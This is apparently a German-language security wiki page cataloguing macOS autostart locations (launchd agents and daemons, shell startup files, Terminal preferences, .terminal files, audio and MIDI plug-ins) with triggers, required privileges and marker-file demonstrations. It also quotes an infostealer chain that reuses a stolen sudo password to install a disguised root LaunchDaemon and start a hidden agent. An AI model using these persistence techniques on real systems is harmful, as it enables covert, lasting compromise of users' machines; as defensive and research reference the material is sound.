# <span class="translation-source-anchor" id="macos-autostart"></span><span class="translation-source-anchor" id="macos-auto-start"></span>Automatischer Start unter macOS

{{#include ../banners/hacktricks-training.md}}

Dieser Abschnitt basiert zu großen Teilen auf der Blogreihe [**Beyond the good ol' LaunchAgents**](https://theevilbit.github.io/beyond/). Ziel ist es, Speicherorte zu identifizieren, an denen das Schreiben einer Datei zur späteren Codeausführung führen kann, sowie das Ereignis, das die Ausführung auslöst, und die dafür erforderlichen Berechtigungen. Dass ein Speicherort vorhanden ist, beweist nicht, dass der Mechanismus aktiviert ist. Die unten erwähnten lokalen Prüfungen wurden unter macOS 26.5.2 (5. Oktober 2026) durchgeführt; sie belegen nicht, wie sich jede macOS-Version verhält.

> [!NOTE]
> „Durch Schreiben ausgelöst“ bedeutet nicht immer „wird unmittelbar nach dem Schreiben ausgeführt“. Manche Speicherorte werden erst bei der Anmeldung, beim Start einer bestimmten Anwendung oder bei einer Aktion des Benutzers gelesen. Schreibzugriff auf eine Payload innerhalb eines bereits konfigurierten Jobs ist außerdem etwas anderes als die Berechtigung, einen neuen Job zu registrieren. Teste eine Technik in einem entbehrlichen Benutzerkonto oder einer VM, bevor du dich darauf verlässt.

## <span class="translation-source-anchor" id="sandbox-umgehung"></span>Sandbox-Bypass

> [!TIP]
> Hier findest du Startorte, die für einen **Sandbox-Bypass** nützlich sind: Du kannst etwas ausführen, indem du es einfach **in eine Datei schreibst** und **wartest**, bis eine sehr **häufige** **Aktion** erfolgt, eine bestimmte **Zeitspanne** vergeht oder du eine **Aktion ausführst, die du normalerweise ausführen kannst** – und zwar innerhalb einer Sandbox und ohne Root-Berechtigungen.

### Launchd

- Nützlich für einen Sandbox-Bypass: [✅](https://emojipedia.org/check-mark-button)
- TCC-Bypass: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="orte"></span><span class="translation-source-anchor" id="locations"></span>Speicherorte

- **`/Library/LaunchAgents`**
  - **Auslöser**: Benutzeranmeldung (oder explizite Registrierung)
  - Root-Berechtigungen erforderlich
- **`/Library/LaunchDaemons`**
  - **Auslöser**: Systemstart (oder explizite Registrierung)
  - Root-Berechtigungen erforderlich
- **`/System/Library/LaunchAgents`**
  - **Auslöser**: Benutzeranmeldung; geschützter Apple-Systemspeicherort
- **`/System/Library/LaunchDaemons`**
  - **Auslöser**: Systemstart; geschützter Apple-Systemspeicherort
- **`~/Library/LaunchAgents`**
  - **Auslöser**: Erneute Anmeldung

Es gibt keinen Speicherort `~/Library/LaunchDaemons`, der von `launchd` durchsucht wird. Benutzerspezifische Jobs gehören nach `~/Library/LaunchAgents`; das Verzeichnis für System-Daemons ist `/Library/LaunchDaemons`. [Apples Anleitung zum Start mit launchd](https://developer.apple.com/library/archive/documentation/MacOSX/Conceptual/BPSystemStartup/Chapters/CreatingLaunchdJobs.html) dokumentiert die durchsuchten Speicherorte.

> [!TIP]
> Interessanterweise enthält **`launchd`** eine eingebettete Property List im Mach-O-Abschnitt `__Text.__config`. Darin sind weitere bekannte Dienste aufgeführt, die launchd starten muss. Außerdem können diese Dienste `RequireSuccess`, `RequireRun` und `RebootOnSuccess` enthalten; das bedeutet, dass sie ausgeführt und erfolgreich abgeschlossen werden müssen.
>
> Wegen der Code-Signierung lässt sich dies natürlich nicht ändern.

#### <span class="translation-source-anchor" id="description--exploitation"></span>Beschreibung und Ausnutzung

**`launchd`** ist der **erste** **Prozess**, den der OX S-Kernel beim Systemstart ausführt, und der letzte, der beim Herunterfahren beendet wird. Er sollte immer die **PID 1** haben. Dieser Prozess **liest und führt** die Konfigurationen aus, die in den **ASEP**-**plists** an folgenden Speicherorten angegeben sind:

- `/Library/LaunchAgents`: Vom Administrator installierte benutzerspezifische Agents
- `/Library/LaunchDaemons`: Vom Administrator installierte systemweite Daemons
- `/System/Library/LaunchAgents`: Von Apple bereitgestellte benutzerspezifische Agents.
- `/System/Library/LaunchDaemons`: Von Apple bereitgestellte systemweite Daemons.

Wenn sich ein Benutzer anmeldet, lädt `launchd` die plists in dessen `~/Library/LaunchAgents` mit den Berechtigungen dieses Benutzers. Jobs werden entsprechend ihren Schlüsseln gestartet; das bloße Laden einer plist bedeutet nicht, dass sofort ein Prozess ausgeführt wird.

Der **Hauptunterschied zwischen Agents und Daemons besteht darin, dass Agents bei der Anmeldung eines Benutzers geladen werden und Daemons beim Systemstart** (da Dienste wie ssh ausgeführt werden müssen, bevor ein Benutzer auf das System zugreift). Außerdem können Agents eine grafische Benutzeroberfläche verwenden, während Daemons im Hintergrund laufen müssen.

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Label</key>
        <string>com.apple.someidentifier</string>
    <key>ProgramArguments</key>
    <array>
        <string>/bin/sh</string>
        <string>-c</string>
        <string>touch /tmp/launched</string>
    </array>
    <key>RunAtLoad</key><true/> <!--Execute at system startup-->
    <key>StartInterval</key>
    <integer>800</integer> <!--Execute each 800s-->
    <key>KeepAlive</key>
    <dict>
        <key>SuccessfulExit</key><false/> <!--Re-execute if exit unsuccessful-->
        <!--If previous is true, then re-execute in successful exit-->
    </dict>
</dict>
</plist>
```

Jedes `ProgramArguments`-Element ist ein separates Argument; `launchd` interpretiert keinen einzelnen String als Shell-Befehl. Das korrigierte Beispiel oben lässt sich mit `plutil -lint /path/to/example.plist` auf seine Syntax prüfen, ohne es zu laden. Siehe den lokalen `man launchd.plist`-Eintrag für `ProgramArguments`, `RunAtLoad` und `KeepAlive`.

#### <span class="translation-source-anchor" id="dateiereignis-trigger-in-vorhandenen-jobs"></span><span class="translation-source-anchor" id="file-event-triggers-in-existing-jobs"></span>Dateiereignis-Trigger in bestehenden Jobs

Ein **bereits geladener** Agent oder Daemon kann `WatchPaths` verwenden, um zu starten, wenn sich ein angegebener Pfad ändert. `QueueDirectories` startet einen Job, solange ein Verzeichnis nicht leer ist; `StartOnMount` startet beim Einhängen eines Volumes. [Apples launchd-Leitfaden](https://developer.apple.com/library/archive/documentation/MacOSX/Conceptual/BPSystemStartup/Chapters/CreatingLaunchdJobs.html#//apple_ref/doc/uid/10000172i-CH2-SW9) enthält Beispiele für `WatchPaths` und `QueueDirectories`. Ein Schreibvorgang in eine überwachte Datei löst den **bereits konfigurierten Job** aus; er ermöglicht nur dann die Ausführung beliebigen Codes, wenn die schreibende Person auch die ausführbare Datei, das Skript oder die vom Job interpretierten Daten kontrollieren kann. Das bloße Schreiben einer neuen plist außerhalb eines durchsuchten oder registrierten Speicherorts lädt sie nicht.

Dieser PoC mit automatischer Bereinigung registriert einen eindeutig benannten **temporären Benutzer-Agenten**, ändert nur seine eigene überwachte Datei und entfernt den Agenten anschließend. Er wurde unter macOS 26.5.2 ohne Abmeldung oder Neustart erfolgreich ausgeführt:

```python
import os, pathlib, plistlib, subprocess, tempfile, time, uuid

label = f"org.hacktricks.watchtest.{uuid.uuid4().hex}"
target = f"gui/{os.getuid()}"
with tempfile.TemporaryDirectory(prefix="ht-watch-") as root:
    base = pathlib.Path(root)
    watched, marker, plist = base / "watched", base / "ran", base / "agent.plist"
    watched.write_text("before\n")
    plist.write_bytes(plistlib.dumps({
        "Label": label,
        "ProgramArguments": ["/usr/bin/touch", str(marker)],
        "WatchPaths": [str(watched)],
        "RunAtLoad": False,
    }))
    subprocess.run(["launchctl", "bootstrap", target, str(plist)], check=True)
    try:
        marker.unlink(missing_ok=True)
        watched.write_text("after\n")
        for _ in range(30):
            if marker.exists():
                break
            time.sleep(0.1)
        print("watch fired:", marker.exists())
    finally:
        subprocess.run(["launchctl", "bootout", f"{target}/{label}"], check=True)
```

Der lokale Lauf gab `watch fired: True` aus, und `bootout` war erfolgreich. `launchctl bootstrap` wird hier nur innerhalb des isolierten PoC verwendet; es wird für einen bereits geladenen Job **nicht** benötigt. Um einen bestehenden Job sicher zu prüfen, lies seine plist und den aufgelösten `ProgramArguments`-Pfad und prüfe dann, ob die betreffende ausführbare oder interpretierte Datei beschreibbar ist, ohne sie zu verändern.

Es gibt Fälle, in denen ein **Agent vor der Anmeldung des Benutzers ausgeführt werden muss**. Solche Agents heißen **PreLoginAgents**. Das ist beispielsweise nützlich, um bei der Anmeldung assistive Technologien bereitzustellen. Sie sind auch unter `/Library/LaunchAgents` zu finden (ein Beispiel findest du [**hier**](https://github.com/HelmutJ/CocoaSampleCode/tree/master/PreLoginAgents)).

> [!TIP]
> Neue Konfigurationsdateien für Daemons oder Agents werden **nach dem nächsten Neustart oder mit** `launchctl load <target.plist>` geladen. Es ist **auch möglich, .plist-Dateien ohne diese Erweiterung zu laden**, und zwar mit `launchctl -F <file>` (diese plist-Dateien werden nach einem Neustart allerdings nicht automatisch geladen).\
> Auch das **Entladen** mit `launchctl unload <target.plist>` ist möglich (der Prozess, auf den die Datei verweist, wird beendet),
>
> Um **sicherzustellen**, dass **nichts** (wie ein Override) die **Ausführung** eines **Agents** oder **Daemons** **verhindert**, führe Folgendes aus: `sudo launchctl load -w /System/Library/LaunchDaemons/com.apple.smdb.plist`

Liste alle Agents und Daemons auf, die vom aktuellen Benutzer geladen wurden:

```bash
launchctl list
```

#### <span class="translation-source-anchor" id="beispiel-für-eine-bösartige-launchdaemon-kette-wiederverwendetes-passwort"></span><span class="translation-source-anchor" id="example-malicious-launchdaemon-chain-password-reuse"></span>Beispiel für eine bösartige LaunchDaemon-Kette (Wiederverwendung eines Passworts)

Ein aktueller macOS-Infostealer verwendete ein **abgegriffenes sudo-Passwort** erneut, um einen Benutzer-Agenten und einen Root-LaunchDaemon abzulegen:<sup>[[1]](#references)</sup>

- Die Agent-Schleife in `~/.agent` schreiben und ausführbar machen.
- Eine plist in `/tmp/starter` erzeugen, die auf diesen Agenten verweist.
- Das gestohlene Passwort mit `sudo -S` erneut verwenden, um die plist nach `/Library/LaunchDaemons/com.finder.helper.plist` zu kopieren, `root:wheel` zu setzen und sie mit `launchctl load` zu laden.
- Den Agenten unbemerkt über `nohup ~/.agent >/dev/null 2>&1 &` starten, um die Ausgabe abzukoppeln.

```bash
printf '%s\n' "$pw" | sudo -S cp /tmp/starter /Library/LaunchDaemons/com.finder.helper.plist
printf '%s\n' "$pw" | sudo -S chown root:wheel /Library/LaunchDaemons/com.finder.helper.plist
printf '%s\n' "$pw" | sudo -S launchctl load /Library/LaunchDaemons/com.finder.helper.plist
nohup "$HOME/.agent" >/dev/null 2>&1 &
```
> [!WARNING]
> Eine in `/Library/LaunchDaemons` abgelegte Daemon-Plist wird nicht dadurch sicher, dass sie einem Benutzer gehört. `launchd` verlangt für Systemjobs geeignete Eigentumsverhältnisse und Berechtigungen und kann eine unsichere Plist ablehnen. Ein Daemon, der root gehört, läuft normalerweise als root, sofern seine Konfiguration kein anderes Konto auswählt. Prüfe `UserName`, `GroupName`, Eigentumsverhältnisse und die Diagnosemeldungen von `launchctl` für den Job; leite die Ausführungsidentität nicht allein vom Namen des Plist-Eigentümers ab.

#### <span class="translation-source-anchor" id="more-info-about-launchd"></span>Weitere Informationen zu launchd

**`launchd`** ist der **erste** Prozess im Benutzermodus, der vom **Kernel** gestartet wird. Der Prozessstart muss **erfolgreich** sein, und der Prozess **darf weder beendet werden noch abstürzen**. Er ist sogar **geschützt** gegen einige **Kill-Signale**.

Eine der ersten Aufgaben von `launchd` besteht darin, alle **Daemons** zu **starten**, beispielsweise:

- **Zeitgesteuerte Daemons**, die zu bestimmten Zeiten ausgeführt werden:
  - `com.apple.atrun.plist` ruft unter macOS 26.5.2 `/usr/libexec/atrun` mit `StartInterval = 30` Sekunden auf; sein tatsächlich aktivierter Status kann vom Schlüssel `Disabled` in der Plist abweichen, da launchd Overrides separat speichert.
  - `com.vix.cron.plist` ruft `/usr/sbin/cron` auf, solange `/usr/lib/cron/tabs` Jobs enthält. `com.apple.systemstats.daily` ist ein anderer geplanter Dienst, nicht der cron-Daemon.
- **Netzwerk-Daemons** wie:
  - `org.cups.cups-lpd`: Lauscht auf TCP (`SockType: stream`) mit `SockServiceName: printer`
    - SockServiceName muss entweder ein Port oder ein Dienst aus `/etc/services` sein.
  - `com.apple.xscertd.plist`: Lauscht auf TCP-Port 1640
- **Pfad-Daemons**, die ausgeführt werden, wenn sich ein bestimmter Pfad ändert:
  - `com.apple.postfix.master`: Überwacht den Pfad `/etc/postfix/aliases`
- **Daemons für IOKit-Benachrichtigungen**:
  - `com.apple.xartstorageremoted`: `"com.apple.iokit.matching" => { "com.apple.device-attach" => { "IOMatchLaunchStream" => 1 ...`
- **Mach-Port:**
  - `com.apple.xscertd-helper.plist`: Gibt im Eintrag `MachServices` den Namen `com.apple.xscertd.helper` an
- **UserEventAgent:**
  - Dieser unterscheidet sich vom vorherigen. Er veranlasst launchd, Apps als Reaktion auf ein bestimmtes Ereignis zu starten. In diesem Fall ist das beteiligte Haupt-Binary jedoch nicht `launchd`, sondern `/usr/libexec/UserEventAgent`. Er lädt Plugins aus dem durch SIP geschützten Ordner /System/Library/UserEventPlugins/, wobei jedes Plugin seinen Initialisierer im Schlüssel `XPCEventModuleInitializer` angibt oder, bei älteren Plugins, im Dictionary `CFPluginFactories` unter dem Schlüssel `FB86416D-6164-2070-726F-70735C216EC0` seiner `Info.plist`.

### <span class="translation-source-anchor" id="shell-startup-files"></span>Shell-Startdateien

Ausführliche Beschreibung: [https://theevilbit.github.io/beyond/beyond_0001/](https://theevilbit.github.io/beyond/beyond_0001/)<sup>[[2]](#references)</sup>\
Ausführliche Beschreibung (xterm): [https://theevilbit.github.io/beyond/beyond_0018/](https://theevilbit.github.io/beyond/beyond_0018/)<sup>[[3]](#references)</sup>

- Nützlich zur Umgehung der Sandbox: [✅](https://emojipedia.org/check-mark-button)
- TCC-Umgehung: [✅](https://emojipedia.org/check-mark-button)
  - Dafür musst du allerdings eine App mit einer TCC-Umgehung finden, die eine Shell ausführt, welche diese Dateien lädt.

#### <span class="translation-source-anchor" id="locations-1"></span>Speicherorte

- **`~/.zshenv`** (oder eine neuere kompilierte **`~/.zshenv.zwc`**)
  - **Auslöser**: Jeder gewöhnliche zsh-Aufruf, einschließlich eines nicht interaktiven `zsh -c`; `zsh -f` überspringt die Startdateien des Benutzers.
- **`~/.zshrc`**
  - **Auslöser**: Start einer interaktiven zsh.
- **`~/.zprofile`, `~/.zlogin`**
  - **Auslöser**: Start einer Login-zsh; diese Dateien werden vor beziehungsweise nach `.zshrc` gelesen.
- **`/etc/zshenv`, `/etc/zprofile`, `/etc/zshrc`, `/etc/zlogin`**
  - **Auslöser**: Öffnen eines Terminals mit zsh
  - Root-Rechte erforderlich
- **`~/.zlogout`**
  - **Auslöser**: Eine Login-zsh wird regulär beendet; dies gilt nicht für jedes Beenden eines Terminals oder einer Shell.
- **`/etc/zlogout`**
  - **Auslöser**: Beenden eines Terminals mit zsh
  - Root-Rechte erforderlich
- Möglicherweise weitere in: **`man zsh`**
- **`~/.bashrc`**
  - **Auslöser**: Eine interaktive **Nicht-Login**-Bash starten. Eine interaktive Login-Bash liest sie nur, wenn eine Login-Datei sie ausdrücklich einbindet.
- **`~/.bash_profile`, `~/.bash_login`, `~/.profile`**
  - **Auslöser**: Start einer Login-Bash; die erste lesbare Datei in dieser Reihenfolge wird ausgeführt. `~/.profile` wird übersprungen, wenn eine der beiden vorherigen Dateien vorhanden ist.
- **`/etc/profile`**
  - **Auslöser**: Start einer Login-Bash; für Änderungen daran sind Root-Rechte erforderlich.
- **`~/.tcshrc`** oder, falls nicht vorhanden, **`~/.cshrc`**
  - **Auslöser**: Start von `tcsh`, einschließlich eines nicht interaktiven `tcsh -c` auf diesem Mac. Der Benutzer muss `tcsh` tatsächlich aufrufen; es ist nicht die standardmäßige macOS-Shell.
- **`~/.login`**
  - **Auslöser**: Start einer Login-`tcsh` nach ihrer rc-Datei.
- `~/.xinitrc`, `~/.xserverrc`, `/opt/X11/etc/X11/xinit/xinitrc.d/`
  - **Auslöser**: Sollten bei xterm ausgelöst werden, aber es **ist nicht installiert**, und selbst nach der Installation wird dieser Fehler ausgegeben: xterm: `DISPLAY is not set`<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="beschreibung--exploitation"></span><span class="translation-source-anchor" id="description--exploitation-1"></span>Beschreibung und Ausnutzung

Beim Start einer Shell-Umgebung wie `zsh` oder `bash` werden **bestimmte Startdateien ausgeführt**. macOS verwendet derzeit `/bin/zsh` als Standardshell. Ob Terminal oder SSH eine Login- oder interaktive Shell startet, hängt von ihrer Konfiguration ab; gehe nicht davon aus, dass jede der oben genannten Dateien in jeder Sitzung ausgeführt wird. `bash` und `sh` sind zwar ebenfalls unter macOS vorhanden, müssen für ihre Verwendung aber ausdrücklich aufgerufen werden.<sup>[[2]](#references)</sup> Die [Referenz zu zsh-Startdateien](https://zsh.sourceforge.io/Doc/Release/Files.html) beschreibt die Reihenfolge, den Override `ZDOTDIR` und die Regel für `.zwc`.

Das folgende schreibgeschützte Experiment verwendete unter macOS 26.5.2 ein temporäres `ZDOTDIR`. Es zeigt, welche Benutzerdateien gelesen wurden; keine echte Shell-Startdatei wurde verändert:

```bash
lab=$(mktemp -d)
for name in zshenv zprofile zshrc zlogin zlogout; do
  printf 'print -r -- %s >> "$ZDOTDIR/seen"\n' "$name" > "$lab/.$name"
done
for flags in -c -ic -lc -lic; do
  : > "$lab/seen"
  ZDOTDIR="$lab" /bin/zsh "$flags" ':'
  printf '%s: %s\n' "$flags" "$(tr '\n' ' ' < "$lab/seen")"
done
rm -r "$lab"
```

Die beobachtete Reihenfolge war `-c`: `zshenv`; `-ic`: `zshenv zshrc`; `-lc`: `zshenv zprofile zlogin`; `-lic`: `zshenv zprofile zshrc zlogin zlogout`. `ZDOTDIR` muss bereits auf das alternative Verzeichnis verweisen; Dateien lediglich in ein beliebiges Verzeichnis zu schreiben, reicht nicht aus.

[Die Bash-Referenz zu Startdateien](https://www.gnu.org/software/bash/manual/html_node/Bash-Startup-Files.html) unterscheidet zwischen Login-Shells und interaktiven Shells. Auf dem macOS-26.5.2-Testrechner ergab ein isoliertes `HOME` mit allen vier Benutzer-Startdateien Folgendes: `bash -c` → keine, `bash -ic` → `.bashrc`, `bash -lc` und `bash -lic` → nur `.bash_profile`. Nach dem Entfernen von `.bash_profile` las die Login-Bash `.bash_login` und nach dessen Entfernung `.profile`. `BASH_ENV` kann eine nichtinteraktive Bash auf eine Datei verweisen lassen, aber diese Umgebungsvariable muss im aufrufenden Prozess bereits gesetzt sein. Ein explizites `exit` aus einer Login-Bash kann ebenfalls `~/.bash_logout` laden.

Das lokale Handbuch zu `tcsh(1)` dokumentiert eine eigene Reihenfolge beim Start. Mit einem temporären `HOME` las `/bin/tcsh -c :` `.tcshrc`, beziehungsweise `.cshrc`, wenn `.tcshrc` nicht vorhanden war. Ein temporäres Login-`tcsh` las `.tcshrc` und `.login`. Bei diesen Prüfungen wurden ausschließlich temporäre Dateien erstellt und entfernt.

### <span class="translation-source-anchor" id="erneut-geöffnete-apps"></span><span class="translation-source-anchor" id="re-opened-applications"></span>Erneut geöffnete Anwendungen

> [!CAUTION]
> Das Einrichten der beschriebenen Ausnutzung und das anschließende Ab- und erneute Anmelden oder sogar ein Neustart führten in den Tests nicht zur Ausführung der App. Möglicherweise muss die App bereits laufen, wenn diese Aktionen ausgeführt werden.

**Ausführliche Beschreibung**: [https://theevilbit.github.io/beyond/beyond_0021/](https://theevilbit.github.io/beyond/beyond_0021/)<sup>[[4]](#references)</sup>

- Nützlich zum Umgehen der Sandbox: [✅](https://emojipedia.org/check-mark-button)
- TCC-Umgehung: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location"></span>Speicherort

- **`~/Library/Preferences/ByHost/com.apple.loginwindow.<UUID>.plist`**
  - **Auslöser**: Neustart mit erneutem Öffnen von Anwendungen

#### <span class="translation-source-anchor" id="beschreibung--exploitation-1"></span><span class="translation-source-anchor" id="description--exploitation-2"></span>Beschreibung und Ausnutzung

Alle erneut zu öffnenden Anwendungen stehen in der plist `~/Library/Preferences/ByHost/com.apple.loginwindow.<UUID>.plist`<sup>[[4]](#references)</sup>

Damit beim erneuten Öffnen der Anwendungen auch deine eigene gestartet wird, musst du **deine App zur Liste hinzufügen**.

Die UUID lässt sich durch Auflisten dieses Verzeichnisses oder mit `ioreg -rd1 -c IOPlatformExpertDevice | awk -F'"' '/IOPlatformUUID/{print $4}'` ermitteln.

Um zu prüfen, welche Anwendungen erneut geöffnet werden, kannst du Folgendes ausführen:

```bash
defaults -currentHost read com.apple.loginwindow TALAppsToRelaunchAtLogin
#or
plutil -p ~/Library/Preferences/ByHost/com.apple.loginwindow.<UUID>.plist
```

Um **eine Anwendung zu dieser Liste hinzuzufügen**, kannst du Folgendes verwenden:

```bash
# Adding iTerm2
/usr/libexec/PlistBuddy -c "Add :TALAppsToRelaunchAtLogin: dict" \
    -c "Set :TALAppsToRelaunchAtLogin:$:BackgroundState 2" \
    -c "Set :TALAppsToRelaunchAtLogin:$:BundleID com.googlecode.iterm2" \
    -c "Set :TALAppsToRelaunchAtLogin:$:Hide 0" \
    -c "Set :TALAppsToRelaunchAtLogin:$:Path /Applications/iTerm.app" \
    ~/Library/Preferences/ByHost/com.apple.loginwindow.<UUID>.plist
```

### <span class="translation-source-anchor" id="terminal-preferences"></span>Terminal-Einstellungen

Artikel: [https://theevilbit.github.io/beyond/beyond_0020/](https://theevilbit.github.io/beyond/beyond_0020/)<sup>[[5]](#references)</sup>

- Nützlich zum Umgehen der Sandbox: [✅](https://emojipedia.org/check-mark-button)
- TCC-Umgehung: [✅](https://emojipedia.org/check-mark-button)
  - Terminal verfügt normalerweise über die FDA-Berechtigungen des Benutzers, der es verwendet.

#### <span class="translation-source-anchor" id="location-1"></span>Speicherort

- **`~/Library/Preferences/com.apple.Terminal.plist`**
  - **Auslöser**: Ein neues Terminal-Fenster oder einen neuen Tab mit dem Profil öffnen, dessen Shell-Einstellungen den Startbefehl enthalten

#### <span class="translation-source-anchor" id="beschreibung--exploitation-2"></span><span class="translation-source-anchor" id="description--exploitation-3"></span>Beschreibung und Ausnutzung

In **`~/Library/Preferences`** werden die Einstellungen des Benutzers für die Anwendungen gespeichert. Einige dieser Einstellungen können eine Konfiguration enthalten, mit der **andere Anwendungen/Skripte ausgeführt werden**.<sup>[[5]](#references)</sup>

Beispielsweise kann Terminal beim Start einen Befehl ausführen:

<figure><img src="../images/image (1148).png" alt="" width="495"><figcaption></figcaption></figure>

Diese Konfiguration wird in der Datei **`~/Library/Preferences/com.apple.Terminal.plist`** wie folgt abgebildet:

```bash
[...]
"Window Settings" => {
    "Basic" => {
      "CommandString" => "touch /tmp/terminal_pwn"
      "Font" => {length = 267, bytes = 0x62706c69 73743030 d4010203 04050607 ... 00000000 000000cf }
      "FontAntialias" => 1
      "FontWidthSpacing" => 1.004032258064516
      "name" => "Basic"
      "ProfileCurrentVersion" => 2.07
      "RunCommandAsShell" => 0
      "type" => "Window Settings"
    }
[...]
```

Wenn das betreffende Profil einen Startbefehl enthält und Terminal diese Einstellung liest, kann eine neue Sitzung mit diesem Profil den Befehl ausführen. [Apples aktueller Terminal-Leitfaden](https://support.apple.com/guide/terminal/trmlshll/mac) dokumentiert den profilspezifischen Befehl unter **Shell → Startup**. Terminal lediglich zu öffnen, ohne eine neue Sitzung mit diesem Profil zu starten, reicht nicht aus. Die folgenden Änderungen an den Einstellungen wurden auf dem Forschungs-Mac **nicht** ausgeführt.

Du kannst dies über die CLI hinzufügen mit:

```bash
# Add
/usr/libexec/PlistBuddy -c "Set :\"Window Settings\":\"Basic\":\"CommandString\" 'touch /tmp/terminal-start-command'" $HOME/Library/Preferences/com.apple.Terminal.plist
/usr/libexec/PlistBuddy -c "Set :\"Window Settings\":\"Basic\":\"RunCommandAsShell\" 0" $HOME/Library/Preferences/com.apple.Terminal.plist

# Remove
/usr/libexec/PlistBuddy -c "Set :\"Window Settings\":\"Basic\":\"CommandString\" ''" $HOME/Library/Preferences/com.apple.Terminal.plist
```

### <span class="translation-source-anchor" id="terminal-scripts--other-file-extensions"></span>Terminal-Skripte / Andere Dateiendungen

- Nützlich zur Umgehung der Sandbox: [✅](https://emojipedia.org/check-mark-button)
- TCC-Umgehung: [✅](https://emojipedia.org/check-mark-button)
  - Terminal hatte früher die FDA-Berechtigungen des Benutzers, der es verwendete

#### <span class="translation-source-anchor" id="location-2"></span>Speicherort

- **Überall**
  - **Auslöser**: Öffnen der jeweiligen Datei `.terminal`, `.command` oder `.tool`

#### <span class="translation-source-anchor" id="description--exploitation-4"></span>Beschreibung und Ausnutzung

Wenn ein Benutzer eine **`.terminal`**-Einstellungsdatei öffnet, kann Terminal aus deren Profil eine Sitzung erstellen; ausführbare Dateien mit den Endungen **`.command`** und **`.tool`** können ebenfalls in Terminal geöffnet werden. Der Auslöser ist das ausdrückliche Öffnen einer Datei, nicht bereits das Öffnen von Terminal. Ob dabei TCC-Zugriffsrechte übernommen werden, hängt von den tatsächlich an Terminal vergebenen Berechtigungen und der versuchten Aktion ab. Das folgende historische Beispiel wurde nicht auf dem für die Untersuchung verwendeten Mac ausgeführt.

Zum Ausprobieren:

```bash
# Prepare the payload
cat > /tmp/test.terminal << EOF
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
	<key>CommandString</key>
	<string>/usr/bin/touch /tmp/ht-terminal-file-marker</string>
	<key>ProfileCurrentVersion</key>
	<real>2.0600000000000001</real>
	<key>RunCommandAsShell</key>
	<false/>
	<key>name</key>
	<string>exploit</string>
	<key>type</key>
	<string>Window Settings</string>
</dict>
</plist>
EOF

# Trigger it
open /tmp/test.terminal

# After inspecting the marker, remove the disposable file and marker:
rm -f /tmp/test.terminal /tmp/ht-terminal-file-marker
```

Du kannst auch Dateien mit den Erweiterungen **`.command`** und **`.tool`** verwenden, die reguläre Shell-Skripte enthalten; sie werden ebenfalls von Terminal geöffnet.

> [!CAUTION]
> Wenn Terminal **Full Disk Access** hat, kann es diese Aktion ausführen (beachte, dass der ausgeführte Befehl in einem Terminalfenster sichtbar sein wird).

### <span class="translation-source-anchor" id="audio-plugins"></span>Audio-Plug-ins

Artikel: [https://theevilbit.github.io/beyond/beyond_0013/](https://theevilbit.github.io/beyond/beyond_0013/)<sup>[[6]](#references)</sup>\
Artikel: [https://posts.specterops.io/audio-unit-plug-ins-896d3434a882](https://posts.specterops.io/audio-unit-plug-ins-896d3434a882)<sup>[[7]](#references)</sup>

- Nützlich, um die Sandbox zu umgehen: [✅](https://emojipedia.org/check-mark-button)
- TCC-Umgehung: [🟠](https://emojipedia.org/large-orange-circle)
  - Du erhältst möglicherweise zusätzliche TCC-Zugriffsrechte

#### <span class="translation-source-anchor" id="location-3"></span>Speicherorte

- **`/Library/Audio/Plug-Ins/HAL`**
  - Root-Rechte erforderlich
  - **Auslöser**: Der Core-Audio-Server lädt ein kompatibles HAL-Geräte-Plug-in; ein Neustart des Servers kann eine erneute Erkennung auslösen
- **`/Library/Audio/Plug-ins/Components`**
  - Root-Rechte erforderlich
  - **Auslöser**: Ein Audio-Host erkennt die installierte Audio Unit und instanziiert sie
- **`~/Library/Audio/Plug-ins/Components`**
  - **Auslöser**: Ein Audio-Host erkennt die installierte Audio Unit und instanziiert sie
- **`/System/Library/Components`**
  - Von Apple bereitgestellter, systemgeschützter Speicherort
  - **Auslöser**: Ein Audio-Host instanziiert eine passende Systemkomponente

#### <span class="translation-source-anchor" id="description"></span>Beschreibung

Den vorherigen Artikeln zufolge ist es möglich, **einige Audio-Plug-ins zu kompilieren** und laden zu lassen.<sup>[[6]](#references)[[7]](#references)</sup>

HAL-Geräte-Plug-ins und Audio Units werden über unterschiedliche Ladepfade geladen. [Apples Leitfaden zum Hosten von Audio Units](https://developer.apple.com/library/archive/documentation/MusicAudio/Conceptual/CoreAudioOverview/ARoadmaptoCommonTasks/ARoadmaptoCommonTasks.html) besagt, dass ein Host eine Komponente finden und instanziieren muss; sie in ein Scan-Verzeichnis zu kopieren oder `coreaudiod` neu zu starten, belegt für sich genommen keine Ausführung. AUv2-Plug-ins laufen im Host-Prozess, während [Apples aktuelle Hinweise zu Audio Units](https://developer.apple.com/documentation/audiotoolbox/incorporating-audio-effects-and-instruments) besagen, dass AUv3 unter macOS standardmäßig in einem separaten Prozess läuft. Welche Anforderungen an Signaturen, Sandbox und Library Validation gelten, hängt vom Host ab. Auf dem für die Untersuchung verwendeten Mac wurde kein Audio-Plug-in installiert oder ausgeführt.

### <span class="translation-source-anchor" id="coremidi-drivers-midiserver"></span>CoreMIDI-Treiber (MIDIServer)

Artikel: [https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/](https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/)<sup>[[53]](#references)</sup>

- Nützlich, um die Sandbox zu umgehen: [✅](https://emojipedia.org/check-mark-button)
  - Dein Code läuft im Prozess `MIDIServer`, nicht in der Sandbox deiner App
- TCC-Umgehung: [🔴](https://emojipedia.org/large-red-circle)
  - `MIDIServer` läuft unter seinem eigenen Sandbox-Profil `seatbelt`

#### <span class="translation-source-anchor" id="location-4"></span>Speicherorte

- **`~/Library/Audio/MIDI Drivers/*.plugin`**
  - Keine Root-Rechte erforderlich (für Benutzer beschreibbar)
  - **Auslöser**: `MIDIServer` wird (neu) gestartet. Der Start erfolgt bei Bedarf, sobald erstmals ein Prozess CoreMIDI verwendet (etwa beim Öffnen von *Audio MIDI Setup*, GarageBand, einer DAW oder einer Seite, die WebMIDI verwendet)
